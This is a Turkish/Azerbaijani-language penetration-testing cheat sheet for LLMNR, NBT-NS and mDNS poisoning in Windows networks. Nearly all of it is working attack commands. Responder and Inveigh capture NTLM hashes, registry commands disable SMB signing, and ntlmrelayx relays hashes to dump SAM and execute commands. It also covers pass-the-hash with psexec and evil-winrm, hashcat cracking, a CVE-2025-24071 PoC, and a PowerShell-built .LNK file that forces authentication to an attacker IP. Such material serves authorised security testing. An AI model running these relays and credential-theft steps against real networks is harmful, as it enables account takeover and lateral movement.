# LLMNR (UDP 5355) / NBT-NS (UDP 137) / mDNS Zehirleme

## Keşif (Enumeration)
```bash
NMAP
nmap -sU --script nbstat.nse -p137 <target-ip-range>

RESPONDER
sudo responder -I eth0 -A ( Analyze Mode )
sudo responder -I eth0 -dwv

/usr/share/responder/logs/
awk '/Username/{u=$0;n=$0;sub(/^.*: */,"",n);gsub(/^ +| +$/,"",n)} /Hash/{if(!(n in s)){s[n]=1;print u;print $0}}' /usr/share/responder/logs/Responder-Session.log

WIRESHARK
llmnr || nbns
udp.port == 5355 (LLMNR)
udp.port == 137 (NetBIOS Name Service)
```

## SMB İmzalama (Signing) Kontrolü
```bash
nmap -p 445 --script smb2-security-mode 192.168.0.0/24

crackmapexec smb 192.168.0.0/24
nxc smb 192.168.0.0/24


## SMB-Signing disabled:
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters" -Name "requiresecuritysignature" -Value 0
Set-ItemProperty -Path "HKLM:\SYSTEM\CurrentControlSet\Services\LanmanServer\Parameters" -Name "enablesecuritysignature" -Value 0

CMD: net stop lanmanserver && net start lanmanserver

```

## Responder
```bash
Target Triggering:
\\<RESPONDER-IP>\Shared
Triggering: Qurbanın özünün səhv yazmasını gözləmək istəmirsənsə, WPAD (Web Proxy Auto-Discovery) hücumunu da Responder-də aktiv saxla (-w parametri ilə). Bu, brauzer açılan kimi avtomatik sorğu yarada bilər.

## Responder 
sudo responder -I eth0 -rdwv -F
tail -f /usr/share/responder/logs/SMB-NTLMv2-*.txt
```

## Inveigh
```powershell
Import-Module .\Inveigh.ps1
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -LLMNR Y -mDNS Y
Invoke-Inveigh -ConsoleOutput Y -NBNS Y -LLMNR Y -mDNS Y -FileUpload L -IP <SPECIAL-IP> -Unique

Invoke-InveighRelay -Target 172.16.0.50 -Command "whoami /all" -ConsoleOutput Y
```

## NTLMRelayX
```bash
Terminal 1: 192.168.1.40 dan gələn NTLM Hash ilə 192.168.1.50 hostuna NTLM Relay edir ( Self-Relay mümkün deyil )
/etc/responder/Responder.conf --> SMB = Off / HTTP = Off

python3 ntlmrelayx.py -t 192.168.1.50 -smb2support ( SAM DUMP )
impacket-psexec -hashes :NTHash administrator@192.168.1.50
evil-winrm -i 192.168.1.50 -u administrator -H NTHash

python3 ntlmrelayx.py -t 192.168.1.50 -smb2support -c "whoami /all" ( EXECUTE COMMAND )

nxc smb 192.168.0.0/24 --gen-relay-list targets.txt
impacket-ntlmrelayx -tf targets.txt -smb2support


### Proxychains vasitəsilə daxil olmaq:
python3 ntlmrelayx.py -t 192.168.1.50 -smb2support -socks ( INTERACTIVE SHELL )
proxychains smbclient //target-ip/C$ -U domain/user

Terminal 2:
sudo responder -I eth0 -dwv -F
```

## Hash Kırma (Hash Cracking)
```bash
hashcat -m 5600 captured.hash /usr/share/wordlists/rockyou.txt
# və ya
john --wordlist=rockyou.txt --format=netntlmv2 captured.hash
```

---

## Tetikleme Yöntemleri

### Windows Explorer Sahteciliği (Spoofing)
```powershell
Condition: Have at least 1 writable SMB share

$ git clone https://github.com/0x6rss/CVE-2025-24071_PoC.git
$ cd CVE-2025-24071_PoC
$ python3 poc.py

smb: \> put exploit.zip

$ sudo responder -I tun0

nxc smb 192.168.0.10 -u 'user' -p 'password' -M scuffy -o SERVER=<attacker_ip> NAME=@test
```

### NTLM Theft
```bash
git clone https://github.com/Greenwolf/ntlm_theft

python3 ntlm_theft.py -g all -s 10.10.14.66 -f media
sudo responder -I tun0 
```

### .LNK Dosyaları ile Tetikleme
```powershell
$objShell = New-Object -ComObject WScript.Shell
$lnk = $objShell.CreateShortcut("C:\Users\Public\@important.lnk")
$lnk.TargetPath = "\\<ATTACKER-IP>\important.png"
$lnk.WindowStyle = 1
$lnk.IconLocation = "%windir%\system32\shell32.dll, 3"
$lnk.Description = "Browsing to the dir this file lives in will perform an authentication request."
$lnk.HotKey = "Ctrl+Alt+O"
$lnk.Save()
```
